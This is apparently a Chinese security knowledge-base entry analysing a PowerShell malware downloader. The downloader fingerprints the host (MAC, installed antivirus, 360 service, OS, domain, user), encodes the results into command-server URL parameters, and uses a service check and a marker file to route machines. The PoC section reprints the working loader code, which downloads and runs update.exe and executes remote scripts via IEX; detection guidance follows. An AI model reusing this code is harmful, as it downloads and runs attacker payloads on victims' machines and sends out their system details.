---
id: code-analysis-reverse-windows-powershell-av-fingerprint-gated-downloader
title: 云端 PowerShell 主机指纹分流：SecurityCenter2 杀软/360 主动防御/域/用户/MAC 拼进 URL 参数，Ddriver 服务与 pp.log 判旧机，new.json/old.json 分路下发
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: powershell-host-fingerprint-gated-c2-downloader
tags:
- powershell
- malware-analysis
- c2
- fingerprint
- antivirus
- wmi
- windows
- defense-evasion
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T15:11:27+08:00'
  notes: 已对照原文全文（去混淆后的 PowerShell）核对：getmac /FO CSV 取 MAC、root\SecurityCenter2 AntiVirusProduct 杀软串（多杀软 a|b）、zhudongfangyu Running 则追加 ZDFY、Win32_OperatingSystem 的 version/OSArchitecture、win32_computersystem 的 Domain、$env:USERNAME 拼 $key；Ddriver 服务非 Running 且 %TEMP%\pp.log 不存在才走新机（dll.exe?3<key> 存 update.exe、睡 10s、shell.application 执行、睡 40s、IEX new.json?3<Status>&size=<size><key>），否则 IEX old.json?3<key>；最后 New-Item pp.log；与原文逐句一致。修正：new.json?3 后无多余 &，SecurityCenter2 查询并非脚本 try/catch 包住（补正说明，同步改 staging 草稿）。IOC 172.104.73.9 与原文一致（原文注明已失效）。原文无受影响版本与 CVE。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-powershell-av-fingerprint-gated-downloader/
draft: false
kb_aliases:
- 主机指纹 URL 参数 C2 分流
- SecurityCenter2 AntiVirusProduct 上报
- zhudongfangyu 360 主动防御检测
- pp.log 感染标记
- Ddriver 服务判已执行
- new.json old.json 分路
---

## 一句话结论

云端下发的 PowerShell 去混淆后先做主机指纹：`getmac /FO CSV` 取 MAC、`Get-WmiObject -Namespace root\SecurityCenter2 -Class AntiVirusProduct` 取杀软显示名、`Get-Service zhudongfangyu` 是否 Running（是则给杀软串追加 `ZDFY`）、`Win32_OperatingSystem` 的 version/OSArchitecture、`win32_computersystem` 的 Domain、`$env:USERNAME`，拼成 `http://<C2>/dll.exe?3&mac=..&av=..&ver=..&bit=..&flag2=..&domain=..&user=..` 拉载荷；并用「`Ddriver` 服务不在 Running 且 `%TEMP%\pp.log` 不存在」判"新机"——新机下载 `update.exe` 后 shell.application 执行、40 秒后把服务状态+文件大小回报 `new.json`，旧机直接 `IEX` 拉 `old.json`；最后 `New-Item %TEMP%\pp.log` 打标记。

## 原理

- **主机指纹采集**：`$mac` 由 `getmac /FO CSV | Select-Object -Skip 1 -first 1 | ConvertFrom-Csv -Header MAC` 取第一块网卡；`$avs` 由 `root\SecurityCenter2` 的 `AntiVirusProduct` 取（多杀软时拼成 `a|b` 串，单个时直接用）；`try { (Get-Service zhudongfangyu).Status -eq "Running" } catch {}` 命中则 `$av += 'ZDFY'`（360 主动防御服务的标志）；version/OSArchitecture 用 `Get-WmiObject -Class Win32_OperatingSystem`，domain 用 `win32_computersystem`，user 用 `$env:USERNAME`。
- **指纹进 URL 参数**：`$key = "&mac="+$mac+"&av="+$av+"&ver="+...+ "&bit="+...+ "&flag2="+$flag+"&domain="+...+ "&user="+$env:USERNAME`，`$flag = test-path "$env:temp\pp.log"` 会把本地是否已有标记一并带上；指纹只做 URL 查询串，C2 可据此决定给不给载荷、给哪一种。
- **已执行标记（双保险）**：`(Get-Service Ddriver).Status -ne "Running"`（样本另一个组件装的 Ddriver 服务）**且** `-not (test-path $path)`（`%TEMP%\pp.log` 不存在）才认为"新机"；任一命中即走旧机分支。
- **新机分支**：`WebClient.DownloadFile($download, "$env:temp\update.exe")` → `Start-Sleep 10s` → 统计 update.exe 大小 → `(New-Object -com shell.application).shellexecute($update_tmp)` 执行 → `Start-Sleep 40s` → 拼 `new.json?3<Ddriver 服务状态>&size=<size><key>` 用 `IEX DownloadString` 回传执行下一段。
- **旧机分支**：直接 `IEX (New-Object Net.WebClient).DownloadString("$download2")`，即 `old.json?3<key>`。
- **收尾打标**：`try { New-Item $path -type file } catch {}` 生成 `%TEMP%\pp.log`；此后 `flag2`、以及 `test-path` 分支都会让脚本走旧机/不重复下载路径（服务在跑时也不会再下载）。
- **用 WMI/SecurityCenter2 反推杀软**是 Windows 上不改注册表就能拿到已装 AV 的常见办法（SecurityCenter2 仅客户端系统有，服务器上拿不到 AV 列表；脚本里显式的 try/catch 只包住 zhudongfangyu 查询与下载段）；`zhudongfangyu` 服务名是 360 主动防御进程的特征。

## 触发条件

- 攻击者已在目标有 PowerShell 执行（如计划任务 `powershell -ep bypass -e <base64>` 拉 `http://v.beahh.com/v` 的后续段）；
- 目标为 Windows 客户端系统（SecurityCenter2 仅在客户端系统存在，服务器上拿不到 AntiVirusProduct 列表）；
- 主机能出网访问 C2（原文 `http://172.104.73.9/` 已失效）；
- 采集需要普通用户即可（getmac / WMI 查询 / 服务状态查询一般无特权要求）。

## 利用步骤

1. 下载/解码云端 PowerShell（`gzinflate(base64_decode)` → `-f` 重排 → Base64+DeflateStream → 反转，见关联卡）。
2. 采集指纹：getmac 的 MAC、AntiVirusProduct 列表、zhudongfangyu 服务、OS version/OSArchitecture、Domain、`$env:USERNAME`，拼 `$key`。
3. 看 `Ddriver` 服务状态与 `%TEMP%\pp.log`：是新机 → 下载 `dll.exe?3<key>` 存 `%TEMP%\update.exe`，睡 10 秒后 shell.application 执行，睡 40 秒后 `IEX` 拉 `new.json?3<服务状态>&size=<size><key>`。
4. 是旧机（服务在跑或 pp.log 在）→ 直接 `IEX` 拉 `old.json?3<key>`。
5. `New-Item %TEMP%\pp.log` 落标记，供下次归类旧机。

## PoC

```powershell
# 指纹采集与 URL 拼接（原文去混淆后的核心，节选）
$mac = (getmac /FO CSV | Select-Object -Skip 1 -first 1 | ConvertFrom-Csv -Header MAC | select-object -expand MAC)
$avs = (Get-WmiObject -Namespace root\SecurityCenter2 -Class AntiVirusProduct).displayName
try { if((Get-Service zhudongfangyu | Sort-Property Status).Status -eq "Running"){ $av += 'ZDFY' } } catch {}
$path = "$env:temp\pp.log"
[string]$flag = test-path $path
$key = "&mac="+$mac+"&av="+$av+"&ver="+(Get-WmiObject -Class Win32_OperatingSystem).version+"&bit="+(Get-WmiObject Win32_OperatingSystem).OSArchitecture + "&flag2=" + $flag + "&domain=" + (Get-WmiObject win32_computersystem).Domain + "&user=" + $env:USERNAME
$download  = "http://<C2>/dll.exe?3"   + $key
$download2 = "http://<C2>/old.json?3"  + $key

if(((Get-Service Ddriver).Status -ne "Running") -and (-not (test-path $path))){
    (New-Object System.Net.WebClient).DownloadFile("$download", "$env:temp\update.exe")
    [System.Threading.Thread]::Sleep(1000*10)
    $size = (Get-ChildItem "$env:temp\update.exe" -recurse | Measure-Object -property length -sum).sum
    $exec = New-Object -com shell.application; $exec.shellexecute("$env:temp\update.exe")
    [System.Threading.Thread]::Sleep(1000*40)
    IEX (New-Object Net.WebClient).downloadstring("http://<C2>/new.json?3" + (Get-Service Ddriver).Status + "&size=" + $size + $key)
}else{
    IEX (New-Object Net.WebClient).DownloadString("$download2")
}
New-Item $path -type file
```

## 变体与关联

- 关联：[[code-analysis-reverse-obfuscation-powershell-envsubstr-index-reorder-deflate-reverse]]（同一样本族的云端载荷去混淆）、[[code-analysis-reverse-windows-smb-worm-port-marker-ms17-010-psexec-autospread]]（同族蠕虫的传播主链）、[[code-analysis-reverse-anti-debug-vbs-wmi-securitycenter2-antivirus-enum]]（同样用 SecurityCenter2 枚举杀软）、[[pentest-c2-wsc-iwscavstatus-fake-av-defender-disable]]、[[defense-incident-response-windows-persistence-triage-run-schtask-service]]。
- 变体：指纹字段可任意加（GUID、屏幕分辨率、电池、城市）；判断"已执行"可从服务/文件换到注册表值、互斥体、计划任务；`new.json`/`old.json` 可换成同一接口按参数返不同脚本；`shellexecute` 可换 `Start-Process`/`Invoke-Item`。
- 检测要点：`root\SecurityCenter2` + `AntiVirusProduct` 的 WMI 查询；`Get-Service zhudongfangyu`；`%TEMP%\pp.log` 文件；`%TEMP%\update.exe`；带 `mac=`/`av=`/`ver=`/`flag2=` 查询串的 URL 访问 `dll.exe`/`old.json`/`new.json`；`Ddriver` 服务名为持久化服务（服务名随机可换）。

## 检测与防御

- 监控 WMI 查询：`SELECT * FROM AntiVirusProduct`（命名空间 `root\SecurityCenter2`）与 `Get-Service` 查询 360 服务可作行为告警组合；
- 监控 `%TEMP%` 下新增 `pp.log`、`update.exe` 与 `shell.application` 的 shellexecute 行为；
- DNS/代理侧按 URL 参数特征（`dll.exe?3&mac=`、`old.json?3`、`new.json?3`）与域名 172.104.73.9 拉黑；
- 检查 `Ddriver` 服务等非常规服务名与其映像路径；清理持久化并删除标记文件后重查。
